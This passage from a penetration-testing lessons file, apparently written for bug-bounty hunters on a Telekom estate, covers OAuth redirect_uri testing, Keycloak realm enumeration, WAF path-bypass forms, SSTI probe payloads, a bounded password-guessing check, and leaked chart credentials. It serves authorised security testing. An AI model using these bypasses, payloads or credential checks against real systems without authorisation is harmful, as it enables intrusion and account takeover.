2. The same with an **empty** `redirect_uris` array — rejected or accepted?
3. With **`javascript:`**, **`data:`** and a plain **`http://`** redirect URI — all should
   be refused.
4. With a **wildcard** (`https://*`, `https://host/*`) — registration may accept it. **The
   decisive test is at the authorize endpoint:** is a URI matching the wildcard accepted?
   If yes, the authorization code can be delivered to any host the attacker chooses.
5. At the authorize endpoint, is the `redirect_uri` **validated against the registered
   one**? An unregistered URI must be refused, and so must a different path on the same
   host.
6. Does the authorize endpoint require a **session** (a 307 to a login page)? Without one,
   no code can be issued at all.
7. Does the token endpoint validate the code AND the PKCE verifier?

**A registration endpoint that accepts an arbitrary `https` URI, with the redirect URI
validated exactly at authorize time and a session required, is not a reportable finding on
its own** — the residual risk needs a victim to click and approve, and without proving
auto-approval that is theory. Say what you measured, and state plainly that no token was
obtained.

## L-FRAMEWORK-WELCOME — a framework's welcome page is a fingerprint AND a route map

A dev/framework server left in production serves its own welcome page from its root:
Mastra ("Mastra Server — your server is running"), FastAPI's `/docs`, Swagger UI,
Hono, and so on. Check three things:

* **the identity** — the framework and often its version, which makes the component's
  known issues searchable;
* **the route table it publishes** — and, on an AI-agent platform, the exact request body
  for the endpoint that *makes the platform act*;
* **whether the marketing origin proxies it** — a second, first-party path to the same
  document is what turns a curiosity into something every visitor of a public page loads.

And always measure the boundary: the data API behind the welcome page is usually closed,
and **proving it is closed is what keeps the finding at information-disclosure severity**.

## L-CENSUS-EXHAUST (short form) and L-KNOWNGOOD-DETECTOR (short form)

* **Census exhaust:** a census that proves a *precondition* is not a census of the
  *defect*. Run the discriminating test over **every** census hit, and map each result
  against the corpus before filing — the new instances are exactly the ones nobody
  tested. (Long form: `triage-validation` → `L-CENSUS-EXHAUST`.)
* **Known-good detector:** probe a path whose answer you already know **before and after**
  every batch. If it still answers `200` while the batch answered `400`/`403`, the batch's
  answers are the **filter's**, not the application's — not a result, not a negative, and
  not something to file as a closed surface. A socket error (timeout, reset) is likewise
  **not an observation**: retry it. (Long form: `triage-validation` →
  `L-KNOWNGOOD-DETECTOR`, `L-SOCKETERROR`, `L-ERRPAGE-POLICY`.)


### L-ESCAPE-PROBE (short) — measure the encoding per character, not per payload

Send one marker per special character (`ZQA" ZQB' ZQC< ZQD> ZQE` ZQF`) and read the bytes
**between** two markers. An alphanumeric marker is useless (alphanumerics survive
URL-encoding), and a substring search for `>`/`"` is fooled by the surrounding markup's own
attribute terminator.

### L-CENSUS-VECTORS (short) — probe four carriers, not one

Query string, **path**, **headers** and **fragment** are four different carriers with four
different escaping behaviours. A query-only census misses the path and the headers.

### L-RUNTIME-SINK-PROBE (short) — patch the sinks at runtime

Patch `innerHTML`/`outerHTML`/`insertAdjacentHTML`/`document.write`/`setAttribute` of
`src|href|action|srcdoc|data|formaction`/jQuery `.html` with recording wrappers, navigate
with a marker, fire `hashchange`, collect sink + stack. Most hits are a **detached `<a>`**
used to resolve a URL — inert. The stack tells you whether the code is the app's or a
library's.

### L-SOURCEMAP-SINK-READ (short) — the map beats the bundle

A public map with `sourcesContent` gives the original source, where a sink's right-hand
side, its reachability and the value's origin are all readable — none of which a minified
bundle shows. Read the lazy chunks too; a dynamically imported component is in its own file.


### L-FLAVOUR-BLIND-CENSUS (short) — enumerate every NAME VARIANT, and diff against the prior evidence file

A fleet census is usually filtered by one naming flavour and the filter is never questioned. The
DIH tenant platform serves the same app from `.shared.`, `.otc-shared.` and `.azure-shared.`, and
all three prior reports kept only `.shared.` — so a per-client remediation driven by that census
missed 17 hosts. **Enumerate every flavour; assert the counts per flavour; diff against the prior
report's own evidence file inside the harness** (`assert host not in census`), and re-test a host the
prior report *did* cover to state whether the defect is still live.

### L-INVALIDCLIENT-NOT-OFF (short) — `invalid_client` means "not in this realm", not "the grant is off"

Keycloak: `invalid_grant` = the grant ran; `invalid_client` = this id is not in this realm;
`unauthorized_client` = the client exists but that grant is off; `unsupported_grant_type` = no such
grant. Prove the reading by sending a known client id to a host in another realm, and prove the realm
can say "off" by finding a grant it refuses.

### L-BYPASS-ASSERT (short) — assert novelty from the prior report's evidence file, not from memory

A bypass claim that is asserted from memory is the easiest claim in a report to get wrong. Read the
prior report's census/evidence file inside your own harness and assert the absence there.


### L-CONTRACT-SERVERS (short) — check the `servers` array of every public OpenAPI document

`servers` is not documentation, it is configuration: openapi-generator, Postman imports, mock
servers and gateways all take the base URL from it. A wrong entry silently redirects every client
built from the contract — and the `Authorization` header with it. `curl -s https://<host>/openapi.json
| jq '.servers'`. If it names a host outside the organisation's domain, whoever owns that name
receives the request.

### L-BROWSER-IS-NOT-THE-CLIENT (short) — mixed content, CORS and CSP break the browser half of a chain

An `https://` page cannot request an `http://` origin, so a "Try it out" in a public Swagger UI
cannot leak a token to a cleartext host. The generated SDK, the CLI, the Postman import and the
server-side integration still will. Say which half you demonstrated and which half you argue.

---

### L-REDIRECTURI-FORWARD (short) — an OAuth redirect_uri defect is TWO defects, and PKCE often saves nothing

Prove both halves on the wire: (1) the app forwards a **browser-supplied** `redirect_uri` into the
authorization request (read the app's own JS — `POST /bff/login {"redirect_uri":"…"}` forwarded
verbatim is the shape), and (2) the identity provider's client **accepts** it. Half 2 is easy to
read: send `redirect_uri=https://example.invalid/cb`; a **login form** means ACCEPTED, *"Invalid
parameter: redirect_uri"* means enforced. Control: a client id that cannot exist never renders a
form, so a form proves "this client exists AND accepted this URI".

**PKCE usually does not save it.** If the **server** generates the `code_challenge` and stores the
verifier in the session cookie it issued to the caller, the attacker who started the flow holds the
verifier and can complete the exchange. Check where the verifier lives before claiming PKCE
mitigates anything.

### L-DIFFERENTIAL-IDP (short) — when two instances disagree, print the FULL authorization URL first

The disagreement is usually *in* the URL: the two instances named different identity providers (one
production, one test) and only one client registration was permissive. Always print the authority,
the realm, the `client_id` and the `redirect_uri` from each before believing a contradiction.

### L-404-VS-405 (short) — a filter that hides short bodies hides a route's existence

Go answers an unmounted path `404` + **9 bytes** (`not found`) and a mounted path with the wrong
verb `405` + **18 bytes** (`method not allowed`). Skipping responses under ~40 bytes collapses two
different facts into one. Print every body, however short, and take a control path that cannot
exist. Same for nginx: a `415` with an **empty** body usually means *your POST had no content type*.

### L-SPA-CATCHALL-BASEPREFIX (short) — the bare path may be the catch-all while the prefixed form is the API

An API under `/capi/…` answers the SPA catch-all at the bare `/v1/…`. Probing both forms yields one
"open" 200 and one 401, and the honest answer is neither. Compare each against a control path;
take the real prefix from the contract's `servers` entry and judge only that.

### L-SERVER-ROUTES-NOT-FLAGS (short) — a client-side feature flag is not a control

A public config exposing `BFF_DEMO_MODE` / `DISABLE_PERMISSION_CHECKS` is not a finding: the flag is
read by the *client*. To close the hypothesis, probe the **server-side routes** the client would use
on every host — if they 404 (against a control that 404s identically), the server never mounted them
and the flag could not have been the control.

### L-TESTIDP-IS-NOT-A-DUPLICATE (short) — a prior report's scope is its own list, not its host

A report that enumerated **three** realms of a host does not cover the **fifth** realm that appeared
later — especially when that realm is the one a customer-facing application authenticates against.
Read the prior report's actual realm/client/path list before calling a candidate a duplicate, and
quote that list in the new report.

### L-LOCALISED-ERROR-STRINGS (short) — never make a discriminator depend on one English phrase

An app that localises its error pages returns the same rejection in another language per realm:
`Invalid parameter: redirect_uri` on one realm, `Ungültiger Parameter: redirect_uri` on the next.
A discriminator matching the English phrase alone reads the other realm as **unclassified**, and
unclassified becomes "not rejected" if unknown is treated as a negative.

Anchor on a stable **token** (the parameter name) plus a set of wordings, or on the machine
field (`{"error":"invalid_grant"}`). A **403** from an authorization endpoint is a different fact
again (*"Bearer-only applications are not allowed to initiate browser login"*) — give it its own
verdict. And print the message, not only the status: on this estate a `400`/`415` was my own
missing `Content-Type`, not the server's verdict.

### L-BOUNDED-CREDENTIAL-CHECK (short) — run it, then report the negative

A finding whose impact needs an account is weak if it says only *"no account was available"* —
that reads as untested. **Run a bounded default-credential check and report the result,
negative included**: which realm, which client, how many user names, how many passwords, how
fast. One realm and one client only; never spray. Classify every answer with the
four-valued discriminator, so the run itself proves the grant ran (`invalid_grant`, not
`invalid_client`). A uniform `invalid_grant` across every attempt IS a result: the grant is
open and unthrottled even though no credential was found.

Keep the check out of the harness — a harness stays a read-only re-runnable proof and must not
replay 210 password attempts. And never inflate the severity on the strength of the check: it
proves the defect, not the takeover.


---

<!-- 2026-11 cross-cutting lessons (appended by the *.roaming.telekom.net customer-premise slice) -->

## 3.12 — Public container registries and Helm charts as a credential surface

A public OCI/Docker registry that hosts an organisation's **own deployment artifacts** is a
credential-dense surface, and it is systematically under-hunted because it is not "a web
app". The artifacts that leak credentials are the ones that *configure* something:

* a **Helm chart image** -- the chart's `values.yaml`, its `templates/`, and especially any
  `| default "<literal>"` or a bare `value: "<literal>"` in a deployment template. A chart
  that ships a credential in its default publishes it to **every consumer** and to **every
  mirror of the image**, and it is baked into the layer tarball where it stays readable
  forever.
* a **`.git/config`** inside an image -- a CI token in the remote URL.
* an **entrypoint / init script** -- `KEYCLOAK_ADMIN_PASSWORD`, `--admin-password`,
  `spring.datasource.password`, a JDBC URL with a password, `_auth=` in `.npmrc`.

Method that works:

1. Enumerate the registry's repositories and **separate the public namespaces from the
   private ones** (`403`/`401` means private -- do not claim anything about it).
2. Prefer the organisation's **own** namespaces over upstream mirrors; a `-----BEGIN
   PRIVATE KEY-----` inside a mirrored upstream chart's README is documentation, not a
   credential.
3. Pull the **layer tarballs**, not just the manifests, and read the files in full.
4. For every credential-shaped literal: **measure its scope with a dead-key control**
   before you call it a finding.
5. **Sweep the whole surface once and write the negatives down.** A registry sweep that
   covered 1 395 repositories produced exactly one live credential -- that number is the
   finding, and it tells the next hunter where NOT to look.

The durable lesson: **a hardcoded credential in a distributed artifact is a leak on every
pull**, so the fix is a CI check (`gitleaks`/`trufflehog` on the chart repository *and* on
the built image), not another manual sweep.


### 3.12 — PUBLIC CHARTS: read the chart, then prove which default is deployed

Telekom's own Catena-X chart `catenax/gds-productdft-helm` publishes, as **literals** in
`values.yaml`:

```
edc.api.control.auth.apikey.key=X-Api-Key
edc.api.control.auth.apikey.value=password
edc.vault.hashicorp.token=hvs.<...>
edc.vault.hashicorp.url=https://vault.cx.dih-cloud.com
```

Two lessons, both target-agnostic:

1. **A chart that ships a credential literal is a leak on every pull** -- the same shape as
   report `299` (the `cost-analyzer` chart's live Google API key). Sweep the chart
   registry for `value:` and `| default` literals, not just for the credential shapes.
2. **The chart's default is not necessarily what is deployed.** Before you claim it, send
   the chart's value and a wrong value to the same gated route and compare. For this estate
   the answer was "identical on every host" -- the gate held, and the lead was CLOSED with a
   proof rather than filed on the strength of a public repository.

---

## L-A-SWEEP-THAT-RETURNS-ALL-ZEROS-IS-SUSPECT-UNTIL-ITS-OWN-REQUEST-BUILDING-IS-PROVEN (2026-11-28)

**A sweep that returns 0 rows has usually not proved a negative — it has proved that its own
requests were never built.** `'...url=https%3A%2F%2F%s%s'` is not a format string: `%3A` is
read as a conversion spec and raises `unsupported format character 'A'`; the exception is
swallowed into `status = 0`; and a `status = 0` row is invisible to a "did it answer X?"
filter — so the sweep reports a clean zero over a corpus it never touched.

**PROOF THE REQUEST-BUILDING FIRST:** print one finished URL and fetch it by hand before
reading any result table. **And a percentage sign in a URL literal makes a sweep ask
nothing at all** — build the URL, then `urllib.parse.quote(url, safe='')`, then pass it as a
`%s` argument.

## L-A-A-SUBSET-OF-A-PRIOR-REPORT-S-HOST-SET-IS-NOT-A-NEW-FINDING (2026-11-28)

**A finding is a set of ASSETS, not a set of numbers.** Before a report gets a number,
compute `|new_hosts − (prior_report_hosts ∪ …)|` against the **closest prior report** — and
**read the prior host lists from their own machine-readable files** (the census, the
harness, the JSON result), not from memory.

**If the difference is zero, the finding is filed.** A draft that re-measured 153 hosts
already covered by two earlier reports (100 %, with the 17 it called "new" being the prior
report's 17 **by name**) was **withdrawn**, not filed — and the score it had inflated to 7.5
over the earlier 5.3 was **inflation by double-counted scale**.

**A MATCHING CLASS + REALM + ENDPOINT + MECHANISM IS A DUPLICATE EVEN WHEN THE COUNTS
DIFFER**, and **if a prior report already states the chain you are about to write, you have
written a summary, not a finding** — read its *related* section, not only its summary.

**KEEP THE WITHDRAWAL AS A DELIVERABLE:** the draft, its evidence and the arithmetic proof,
**with the proof exiting non-zero if the overlap is ever below 100 %**.

## L-A-READ-THE-ERROR-PAGE-THE-STATUS-IS-NOT-THE-VERDICT (2026-11-28)

A response carrying a `400` and a 19 999-byte themed error page is **not a negative — it is
an UNREAD verdict**. A verdict function that looked for markers matched **none of its own
markers**, because the platform rendered the message inside its own themed template
(*"Registration not allowed"*). **Strip the markup, collapse the whitespace, and read the
sentence a human would see.** The same applies to a control flow, a WAF page, and a
framework's error document.

**And a GENERIC error message cannot tell a sound gate from a broken one** — four forged
tokens (not-a-token, `alg=none`, `HS256` with a wrong secret, and a **well-formed `RS256`
with a wrong key**) all answered the same `403 "Failed to decode token"`. **The
discriminator is the forgery that is structurally PERFECT**: it reaches the signature path,
so the same error proves the signature **is** checked. **Always include a well-formed token
signed with the wrong key in the matrix** — without it, a broken gate and a sound gate look
identical.

## L-A-AN-UNTHROTTLED-PASSWORD-GRANT-CHAIN-NEEDS-THE-REGISTRATION-ENDPOINT (2026-11-28)

An unthrottled password-grant surface on a realm with a **published** user directory is a
*blind* attack until something tells the attacker **which usernames exist** — and **the only
source of that is self-registration.** **Probe the registration endpoint before writing the
chain**, on **both** the realm and **any in-scope proxy** for it, and read the page's prose:
the registration form (usable) · *"Registration not allowed"* (closed) · *"Invalid
parameter"* (**the parameter was wrong — not a verdict on the policy**, so re-probe with a
client id that exists in that realm before concluding anything).

## L-A-A-PATH-MOUNTED-APPLICATION-IS-INVISIBLE-TO-A-ROOT-PATH-CENSUS (2026-11-28)

**AN APPLICATION MOUNTED UNDER A PATH PREFIX ANSWERS 404 FOR EVERY ROOT PATH** — so a census
that probes `/realms/master`, `/api/v1/…` or `/swagger.json` concludes "nothing here" and
moves on. **THE CLASS HAD never BEEN SWEPT ESTATE-WIDE**, and the sweep (263 hosts × 23
prefixes = 12 361 requests) left **exactly one** instance unaccounted for.

**THE METHOD: PROBE THE PREFIXES.** Take the host set, take a prefix list, and join every
prefix to the two paths that answer on a real instance — **plus a ROOT CONTROL on every
host**, so a root-mounted instance is told apart from a path-mounted one. **THE VERDICT IS
THE BODY: A GENERIC JSON ERROR IS NOT A PRODUCT SIGNATURE** (a Spring Boot app answers
`{"error":"Unable to find matching target resource method"}` for EVERY unknown path — **305 of
332 raw hits were Spring**). **THE STRICT SIGNATURE IS THE PRODUCT'S OWN** (`"HTTP 405 Method
Not Allowed"`, `RESTEASY00x`, a realm document).

**AND THE TWO GATES THAT TURN A SWEEP INTO A FINDING:**
1. **THE SCOPE GATE** — an out-of-scope host is not a finding no matter what it does.
2. **THE DUPLICATE GATE** — **a host is a SUBJECT of a report if it is in that report's TITLE
   OR HEADER TABLE, not merely mentioned in its body**, and **the class score must be read
   before the scale is counted.**

**THE STYLE OF THE FINDING IS OFTEN THE DRIFT: THE PRODUCTION FLAVOURS ARE IP-RESTRICTED
(403) AND THE DEV FLAVOUR IS NOT** — so the report says which siblings already carry the
control, and a fix scoped to the production hostnames is shown to leave the dev one running.

## L-A-A-USERNAME-ORACLE-NEEDS-AN-ALIAS-THAT-CANNOT-EXIST (2026-11-28)

**A CLAIM THAT "THIS IDENTIFIER EXISTS" must BE TESTED AGAINST AN IDENTIFIER THAT CANNOT
EXIST** — the negative control. **WITHOUT IT, A CONTROL BUILT ON A MALFORMED REQUEST (A BAD
CSRF, A MISSING FIELD, A WRONG CONTENT-TYPE) READS AS "THE IDENTIFIER DOES NOT EXIST"**, and
the finding becomes a measurement artefact. **THE REFUTED CASE, MEASURED:** the marker
element was emitted for **every** alias; the next-stage form was served for **any** alias,
including one that cannot exist; the timing did not separate them (**1.09×**); and the
next-stage answer was identical for all four aliases. **THE REAL DISCRIMINATOR WAS THE CSRF
TOKEN** — and the "invalid identifier" control had been an **invalid-CSRF request**.

**AND COMPARE WITHIN THE SAME DEPLOYMENT:** the three deployments answered the same page at
**549 / 553 / 555** bytes, so **the length tracked the DEPLOYMENT, not the USERNAME** — and
comparing across deployments manufactures a false "three shapes".

---

## L-A-A-A-WAF-BYPASS-VERDICT-IS-THE-BODY-NOT-THE-STATUS (2026-11-29)

**An edge rule that returns `403` is not a wall, it is a STRING MATCHER.** Every path-canonicalisation
disagreement between a proxy and an origin is a potential bypass — the classic set is **realm-name
case variation**, **the URL matrix parameter (`;`)**, **the encoded slash**, **the backslash**,
**the double slash**, **the dot-segment**, **the encoded dot**, **the null byte**, and **the
trailing semicolon-parameter**.

**THE VERDICT IS THE BODY, AND THE BODY must CARRY WHAT THE PATH PROMISED.** A bypass is a path
that returns **the application's own answer** — the console page, a Keycloak document, a token
endpoint that evaluates the credential. **A 400, a 403, a 404 and a 502 are ALL NOT-BYPASSES,
however interesting they are** — and the reason matters, because it is the reason the triager will
give:

* **the edge's own 400/404** — the edge rejected the malformed path EARLIER IN THE PIPELINE. It
  carries none of the content the path promised. **The gate did not open; the request never got
  to the thing behind it.**
* **the upstream's 502** — the request REACHED the application and the application FAILED. Still no
  content. **A 502 is a signal to chase, not a finding.**
* **the application's own 404** — **this is the interesting one: the edge rule WAS bypassed and the
  application WAS reached.** But if the thing you wanted is still not there (the realm name is
  **not case-folded**, so `/realms/Master/` reaches the app and the app says "Realm not found"), then
  **the console was not reached and there is no finding.**

**AND THE HARDENING IS REAL — do not REPLAY A BYPASS THE VENDOR HAS FIXED.** Modern Keycloak
deployments **validate the path themselves** and answer:
`{"error":"invalidCharacter","error_description":"Request path contains invalid character ';'"}`
and `{"error":"missingNormalization","error_description":"Request path not normalized"}`.
**A report-215-style "the matrix parameter bypasses the deny rule" is DEAD on every deployment that
validates its own path** — and the modern deployments are the majority. **Check the deployment's
generation before you build a report on a canonicalisation trick.**

## L-A-A-A-THREE-STRIKES-ON-A-FLAKY-SIGNAL (2026-11-29)

**A 502 that becomes a 403 on the re-run was never a signal.** In an 8 624-request bypass sweep the
only host whose answer differed from its control was a **leading-backslash form that returned
`502 "Server Error"`** on the three `pasm.gc` hosts — which reads exactly like "the edge no longer
answers this path, the upstream does". **A RE-RUN ANSWERED A CONSISTENT 403: THE FIRST 502 WAS
TRANSIENT UPSTREAM FLAKINESS.**

**THE RULE: a signal that does not reproduce is not a signal.** Re-run every anomaly at least
**twice**, and on a **different worker and a different connection**, before it is allowed to become a
lead. **A one-shot 502/503/timeout is the most common false positive in edge-rule work**, because
an upstream that is momentarily unhealthy answers exactly as if a gate opened.

## L-A-A-A-FOLLOW-THE-REDIRECT-BEFORE-CALLING-IT-A-BYPASS (2026-11-29)

**A 3xx IS A STEP IN THE FLOW, NOT THE END.** The dot-segment and dot-dot forms answered
**302 with an EMPTY body**, pointing back at the canonical (blocked) path — **and following the
redirect returns the same 403.** So the harness that only compared the FIRST response would have
counted two "bypasses" that are in fact the edge normalising the request and then blocking it.

**Follow the redirect, and record the FINAL status AND the FINAL body.** **A redirect that lands
back on the blocked path is not a bypass either** — the gate held.

## L-A-A-A-A-VOCABULARY-THAT-IS-THE-WRONG-NOUN-IS-NOT-A-SWEEP (2026-11-29)

**A 99 959-name corpus of HOSTNAME LABELS (`reverse`, `trap`, `uat-trap`, `caas-t3413`) is not a
realm-name vocabulary.** Feeding it to a realm census means 26 hosts x 100 000 requests of noise
and a budget that dies before the first real realm is found.

**The right vocabulary is what the ESTATE ITSELF NAMES:** the realm names in the filed reports,
the realm names in the live corpus (paths like `/realms/<name>`), and the built-ins — **50 names
instead of 99 959, every one of them a realm the estate actually names.** **When you harvest a
corpus, CHECK WHAT NOUN IT IS BEFORE YOU SPEND IT.**

## L-A-A-A-A-CENSUS-NEEDS-A-UNIVERSE-SHAPED-CONTROL (2026-11-29)

**A census that has no control that CANNOT EXIST has not been proven to discriminate.** The realm
census must include one name shaped like a realm but impossible (`zzz-realm-does-not-exist-9x7`)
and that name **must not appear**. **The same goes for the client probe:** a made-up `client_id`
(`zzctrl-no-such-client-9f2b`) proves the realm is real and the path is right before any real
client is asked about.

**AND THE THREE-VALUED VERDICT IS WHAT MAKES A PER-CLIENT POLICY READABLE:**
`invalid_grant` = **the grant RAN** · `unauthorized_client` = **the client EXISTS but may not use
the grant** · `invalid_client` = **the client does not exist**. **In Keycloak the OAuth2 password
grant is a PER-CLIENT policy**, so a sweep that only asks about `admin-cli` learns nothing about a
realm's own business clients — and **`unauthorized_client` is the only answer that proves a client
exists.**

## L-A-A-A-A-A-CENSUS-IS-ONLY-AS-WIDE-AS-ITS-VOCABULARY (2026-11-29)

**A REPORT THAT SAYS "I CHECKED N NAMES" HAS PROVED NOTHING ABOUT THE NAMES IT DID NOT CHECK.**
A filed report stated that a Keycloak instance carried **one** realm, with the note *"21 realm
names probed"*. **Re-running the census with 22 003 names and a control name found THREE
realms** — the third with its own signing key, a public administration console and a running
password grant.

**SO BEFORE FILING ANY CENSUS-BASED NEGATIVE, ASK WHAT THE LIST WAS AND WHETHER A WIDER ONE
EXISTS.** The hunt's harvested corpus is two to three orders of magnitude larger than a
hand-written list. **AND PUT A UNIVERSE-SHAPED CONTROL IN EVERY CENSUS** — one name shaped like
the thing that cannot exist — **and assert it does not appear.**

**THE DISCRIMINATOR IS THE BODY, NOT THE STATUS**: a realm that does not exist answers
`404 {"error":"Realm does not exist"}`; a client that does not exist answers
`401 {"error":"invalid_client"}`. **On some hosts every client answers `unauthorized_client`,
and there that error proves NOTHING** — so the state is *unmeasurable* and no claim may be made.

## L-A-A-A-A-A-THE-REDIRECT-TARGET-IS-THE-APPLICATION-S-OWN-LOGIN-PAGE (2026-11-29)

**When an application builds a redirect target from a client-supplied host header, the client
chooses where the browser goes — and on a LOGIN PAGE that is a phishing primitive, not an open
redirect.** **THE PROOF THAT THE HOST PORTION IS THE CLIENT-SUPPLIED PART IS THE APPLICATION'S
OWN PORT STILL BEING IN THE URL**: an application that builds `scheme://<host>:<its own
port><path>` leaves the port alone, so a changed host with an unchanged port can only mean the
host was the client's.

**THREE FALSE POSITIVES, THREE RULES:** a page that **dumps the request headers** → the marker
must be **the HOST of a URL** (`http://MARK` / `https://MARK` / `//MARK` / `host=MARK`), because
**an attribute-or-parameter pattern matches the header dump and manufactures a finding**; a page
that **already contains the string** → **the control** (no header) must not contain the marker; a
signal that **reproduces once** → **two distinct markers**.

**MARK WITH AN RFC 2606 `.invalid` NAME** — it can never resolve, so nothing is ever sent to a
third party. **AND CHECK THE BODY FOR A SECOND DELIVERY MECHANISM** — a
`<meta http-equiv="refresh">` to the attacker's host survives a client that ignores `Location`.

## L-A-A-A-A-A-A-NUMBER-APPEARING-SOMEWHERE-IN-A-PAGE-IS-NOT-A-TEMPLATE-EVALUATION (2026-11-29)

**THE FIRST SSTI VERDICT IN A CLASS SWEEP PRODUCED 78 "INJECTIONS" OUT OF 319 REFLECTORS, AND
EVERY ONE INSPECTED WAS JUNK** — an object-storage bucket listing whose XML contained `49`, a
403 "Access Denied" page whose *reference number* contained `49`, a WAF block page.

**THE VERDICT must BE POSITIONAL**: take the bytes that PRECEDE the marker in the control
response; the payload response must contain **that exact run of bytes** with the **evaluated
result in the marker's place**. **AND THE RESPONSE must BE A `200`** — a WAF block and an error
page are the edge and the application *refusing* the request.

**AND THE ENGINE MATRIX must BE SENT IN FULL** — `{{7*7}}` does nothing on Freemarker,
Velocity, ERB or Thymeleaf, so a sweep that only sends one syntax reports a clean estate on
hosts that are wide open:

```
{{7*7}}    -> 49        Jinja2 / Twig          ${7*7}   -> 49   Freemarker / Velocity / Mako
{{7*'7'}}  -> 7777777   Jinja2 (Twig coerces)  #{7*7}   -> 49   Freemarker
<%= 7*7 %> -> 49        ERB (Ruby)              *{7*7}   -> 49   Thymeleaf (Spring)
```

**AND THE REFLECTION CENSUS COMES FIRST** — a payload sent to a host that does not reflect it
proves nothing. **AND THE REFLECTED VALUE must BE IN THE MARKER'S SLOT**, not merely somewhere
on the page.